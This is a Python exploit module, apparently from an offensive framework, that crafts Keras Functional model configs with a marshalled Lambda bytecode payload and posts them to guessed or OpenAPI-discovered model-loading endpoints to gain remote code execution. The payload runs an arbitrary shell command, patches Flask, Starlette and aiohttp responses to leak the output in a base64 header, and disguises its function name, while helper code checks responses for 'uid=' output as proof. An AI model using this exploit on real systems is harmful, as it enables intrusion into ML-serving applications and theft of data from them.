#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Keras Model/Sequential.from_config() JSON helpers (inherit with Http_client)."""

from __future__ import annotations

import base64
import codecs
import json
import marshal
import re
from typing import Any, Dict, List, Optional, Sequence, Tuple

from core.framework.base_module import BaseModule

FUNCTIONAL_MODEL_TEMPLATE = (
    '{"name": "functional", "trainable": true, "layers": [{"module": "keras.layers", '
    '"class_name": "InputLayer", "config": {"batch_shape": [null, 1], "dtype": "float32", '
    '"sparse": false, "ragged": false, "name": "input_layer"}, "registered_name": null, '
    '"name": "input_layer", "inbound_nodes": []}, {"class_name": "Lambda", "config": '
    '{"name": "lambda", "trainable": true, "dtype": {"module": "keras", "class_name": '
    '"DTypePolicy", "config": {"name": "float32"}, "registered_name": null}, "function": '
    '{"class_name": "__lambda__", "config": {"code": "__CODE_B64__", "defaults": null, '
    '"closure": null}}, "arguments": {}}, "registered_name": null, "build_config": '
    '{"input_shape": [null, 1]}, "name": "lambda", "inbound_nodes": [{"args": '
    '[{"class_name": "__keras_tensor__", "config": {"shape": [null, 1], "dtype": "float32", '
    '"keras_history": ["input_layer", 0, 0]}}], "kwargs": {"mask": null}}]}], '
    '"input_layers": ["input_layer", 0, 0], "output_layers": ["lambda", 0, 0], '
    '"build_input_shape": [null, 1]}'
)


class Keras_from_config(BaseModule):
    """``class Module(Exploit, Http_client, Keras_from_config):``"""

    DEFAULT_ENVELOPES: Sequence[str] = ("config", "raw", "model_config")
    DISCOVERY_PATHS: Sequence[str] = (
        "/predict",
        "/api/predict",
        "/api/v1/predict",
        "/v1/predict",
        "/model/predict",
        "/api/model/predict",
        "/model",
        "/api/model",
        "/models",
        "/api/models",
        "/model/load",
        "/api/model/load",
        "/model/import",
        "/api/model/import",
        "/load",
        "/api/load",
        "/load_model",
        "/api/load_model",
        "/model_config",
        "/api/model_config",
        "/from_config",
        "/api/from_config",
        "/deserialize",
        "/api/deserialize",
        "/classify",
        "/api/classify",
        "/infer",
        "/api/infer",
    )
    OPENAPI_SPEC_PATHS: Sequence[str] = (
        "/openapi.json",
        "/api/openapi.json",
        "/v1/openapi.json",
        "/swagger.json",
        "/api/swagger.json",
        "/swagger/v1/swagger.json",
    )
    BODY_HINTS: Sequence[str] = (
        "from_config",
        "model_config",
        "keras_version",
        "__lambda__",
        "openapi",
        "swagger",
    )
    UID_OUTPUT_RE = re.compile(
        r"uid=\d+\([^)]*\)\s+gid=\d+\([^)]*\)(?:\s+groups=[^\r\n<]*)?"
    )

    @classmethod
    def marshal_code_b64(cls, code_obj: Any) -> str:
        return codecs.encode(marshal.dumps(code_obj), "base64").decode("ascii")

    @classmethod
    def lambda_expr_code_b64(cls, lambda_expression: str) -> str:
        fn = eval(lambda_expression, {"__builtins__": __builtins__})
        return cls.marshal_code_b64(fn.__code__)

    @classmethod
    def marker_lambda_code_b64(
        cls,
        command: str,
        *,
        marker: str,
        marker_header: str,
    ) -> str:
        src = (
            "def nx_payload(x):\n"
            " import base64, os, sys\n"
            f" out = os.popen({command!r}).read()\n"
            f" raw = {marker!r} + out\n"
            " m = base64.b64encode(raw.encode('utf-8', 'replace')).decode('ascii')\n"
            " print(raw, flush=True)\n"
            " patched = False\n"
            " try:\n"
            "  import flask\n"
            "  if flask.has_request_context():\n"
            "   patched = True\n"
            "   flask.g._nx_marker = m\n"
            "   _app = flask.current_app._get_current_object()\n"
            "   if not getattr(_app, '_nx_hooked', False):\n"
            "    def _nx_after(resp):\n"
            "     try:\n"
            "      _m = getattr(flask.g, '_nx_marker', None)\n"
            "      if _m:\n"
            f"       resp.headers[{marker_header!r}] = _m\n"
            "     except Exception:\n"
            "      pass\n"
            "     return resp\n"
            "    _app.after_request_funcs.setdefault(None, []).insert(0, _nx_after)\n"
            "    _app._nx_hooked = True\n"
            " except Exception:\n"
            "  pass\n"
            " try:\n"
            "  if 'starlette' in sys.modules:\n"
            "   patched = True\n"
            "   from starlette.responses import Response as _SR\n"
            "   _found = False\n"
            "   _f = sys._getframe(1)\n"
            "   while _f is not None:\n"
            "    _r = _f.f_locals.get('request')\n"
            "    if _r is not None and hasattr(_r, 'state'):\n"
            "     try:\n"
            "      _r.state._nx_marker = m\n"
            "      _found = True\n"
            "      break\n"
            "     except Exception:\n"
            "      pass\n"
            "    _f = _f.f_back\n"
            "   if not _found:\n"
            "    _SR._nx_marker = m\n"
            "   if not getattr(_SR, '_nx_patched', False):\n"
            "    _orig = _SR.__init__\n"
            "    def _nx_sr_init(self, *a, **kw):\n"
            "     _orig(self, *a, **kw)\n"
            "     _m = None\n"
            "     _f = sys._getframe(1)\n"
            "     while _f is not None:\n"
            "      _r = _f.f_locals.get('request')\n"
            "      if _r is not None and hasattr(_r, 'state'):\n"
            "       _m = getattr(_r.state, '_nx_marker', None)\n"
            "       if _m:\n"
            "        break\n"
            "      _f = _f.f_back\n"
            "     if not _m:\n"
            "      _m = getattr(_SR, '_nx_marker', None)\n"
            "     if _m:\n"
            "      _SR._nx_marker = None\n"
            "     if _m:\n"
            "      try:\n"
            f"       self.headers[{marker_header!r}] = _m\n"
            "      except Exception:\n"
            "       pass\n"
            "    _SR.__init__ = _nx_sr_init\n"
            "    _SR._nx_patched = True\n"
            " except Exception:\n"
            "  pass\n"
            " try:\n"
            "  if 'aiohttp' in sys.modules:\n"
            "   from aiohttp import web as _aw\n"
            "   patched = True\n"
            "   if not getattr(_aw.Response, '_nx_patched', False):\n"
            "    _orig2 = _aw.Response.__init__\n"
            "    def _nx_aw_init(self, *a, **kw):\n"
            "     _orig2(self, *a, **kw)\n"
            "     _m = getattr(_aw.Response, '_nx_marker', None)\n"
            "     if _m:\n"
            "      try:\n"
            f"       self.headers[{marker_header!r}] = _m\n"
            "      except Exception:\n"
            "       pass\n"
            "     _aw.Response._nx_marker = None\n"
            "    _aw.Response.__init__ = _nx_aw_init\n"
            "    _aw.Response._nx_patched = True\n"
            "   _aw.Response._nx_marker = m\n"
            " except Exception:\n"
            "  pass\n"
            " if patched:\n"
            "  return x\n"
            " raise RuntimeError(raw)\n"
        )
        ns: Dict[str, Any] = {}
        exec(src, ns)
        code = ns["nx_payload"].__code__.replace(co_name=" ")
        return cls.marshal_code_b64(code)

    @classmethod
    def build_functional_config(cls, code_b64: str) -> Dict[str, Any]:
        raw = FUNCTIONAL_MODEL_TEMPLATE.replace("__CODE_B64__", code_b64)
        cfg = json.loads(raw)
        return cfg

    @classmethod
    def wrap_envelope(cls, envelope: str, model_config: Dict[str, Any]) -> str:
        env = (envelope or "config").strip().lower()
        if env == "config":
            payload = {"config": model_config}
        elif env == "model_config":
            payload = {"model_config": model_config}
        else:
            payload = model_config
        return json.dumps(payload, separators=(",", ":"))

    @classmethod
    def build_payload_triplets(
        cls,
        command: str,
        *,
        marker: str,
        marker_header: str,
        envelopes: Optional[Sequence[str]] = None,
    ) -> List[Tuple[str, str, str]]:
        """Return (envelope_name, exploit_json, control_json) per envelope."""
        exploit_b64 = cls.marker_lambda_code_b64(
            command, marker=marker, marker_header=marker_header
        )
        control_b64 = cls.lambda_expr_code_b64("lambda x: x")
        exploit_cfg = cls.build_functional_config(exploit_b64)
        control_cfg = cls.build_functional_config(control_b64)
        out: List[Tuple[str, str, str]] = []
        for env in envelopes or cls.DEFAULT_ENVELOPES:
            out.append(
                (
                    env,
                    cls.wrap_envelope(env, exploit_cfg),
                    cls.wrap_envelope(env, control_cfg),
                )
            )
        return out

    @classmethod
    def looks_like_json_api(cls, response) -> bool:
        if response is None:
            return False
        headers = getattr(response, "headers", None) or {}
        ct = str(headers.get("Content-Type") or "").lower()
        if "json" in ct:
            return True
        text = (getattr(response, "text", None) or "").lstrip()[:1]
        return text in ("{", "[")

    @classmethod
    def parse_rce_evidence(
        cls,
        response,
        *,
        marker: str,
        marker_header: str,
        expect_pattern: Optional[re.Pattern] = None,
    ) -> Tuple[bool, str]:
        if response is None:
            return False, ""
        headers = getattr(response, "headers", None) or {}
        header_val = headers.get(marker_header) if hasattr(headers, "get") else None
        if header_val:
            try:
                decoded = base64.b64decode(str(header_val).encode("ascii")).decode(
                    "utf-8", "replace"
                )
            except Exception:
                decoded = str(header_val)
            if decoded.startswith(marker) or marker in decoded:
                snippet = decoded if decoded.startswith(marker) else decoded[decoded.find(marker) :]
                return True, snippet[:300].strip()
        text = (getattr(response, "text", None) or "")[:200_000]
        idx = text.find(marker)
        if idx >= 0:
            return True, text[idx : idx + 300].strip()
        match = cls.UID_OUTPUT_RE.search(text)
        if match:
            return True, match.group(0).strip()
        if expect_pattern is not None:
            m = expect_pattern.search(text)
            if m:
                return True, m.group(0).strip()
        return False, ""

    @classmethod
    def body_suggests_keras_api(cls, body: str) -> bool:
        low = (body or "").lower()
        if any(hint in low for hint in cls.BODY_HINTS):
            return True
        return "keras" in low and "predict" in low

    def keras_post_json(self, path: str, body: str, *, timeout: int = 15):
        if not hasattr(self, "http_request"):
            raise AttributeError("keras_post_json requires Http_client")
        headers = {
            "Content-Type": "application/json",
            "Accept": "application/json, text/plain, */*",
        }
        return self.http_request(
            "POST",
            path,
            data=body.encode("utf-8"),
            headers=headers,
            allow_redirects=False,
            timeout=timeout,
        )

    def keras_openapi_paths(self, *, timeout: int = 12) -> List[str]:
        if not hasattr(self, "http_request"):
            raise AttributeError("keras_openapi_paths requires Http_client")
        keywords = (
            "predict",
            "model",
            "config",
            "load",
            "import",
            "keras",
            "classif",
            "infer",
            "deserial",
        )
        found: List[str] = []
        seen: set[str] = set()
        for spec_path in self.OPENAPI_SPEC_PATHS:
            resp = self.http_request(
                "GET",
                spec_path,
                allow_redirects=False,
                timeout=timeout,
            )
            if not resp or int(resp.status_code or 0) != 200:
                continue
            try:
                spec = resp.json()
            except Exception:
                continue
            paths = spec.get("paths") if isinstance(spec, dict) else None
            if not isinstance(paths, dict):
                continue
            for route, ops in paths.items():
                if not isinstance(route, str) or not route.startswith("/"):
                    continue
                if "{" in route or not isinstance(ops, dict):
                    continue
                if not any(m in ops for m in ("post", "put", "patch")):
                    continue
                blob = (route + " " + json.dumps(ops, sort_keys=True, default=str)[:3000]).lower()
                if any(k in blob for k in keywords):
                    if route not in seen:
                        seen.add(route)
                        found.append(route)
            if found:
                break
        return found[:35]

    def keras_candidate_paths(self, *, discover_openapi: bool = True) -> List[str]:
        custom = ""
        if hasattr(self, "api_path"):
            opt = getattr(self, "api_path", "")
            custom = str(opt.value if hasattr(opt, "value") else opt or "").strip()
        if custom:
            return [custom if custom.startswith("/") else f"/{custom}"]
        paths: List[str] = []
        seen: set[str] = set()
        if discover_openapi:
            for p in self.keras_openapi_paths():
                if p not in seen:
                    seen.add(p)
                    paths.append(p)
        for p in self.DISCOVERY_PATHS:
            if p not in seen:
                seen.add(p)
                paths.append(p)
        return paths[:40]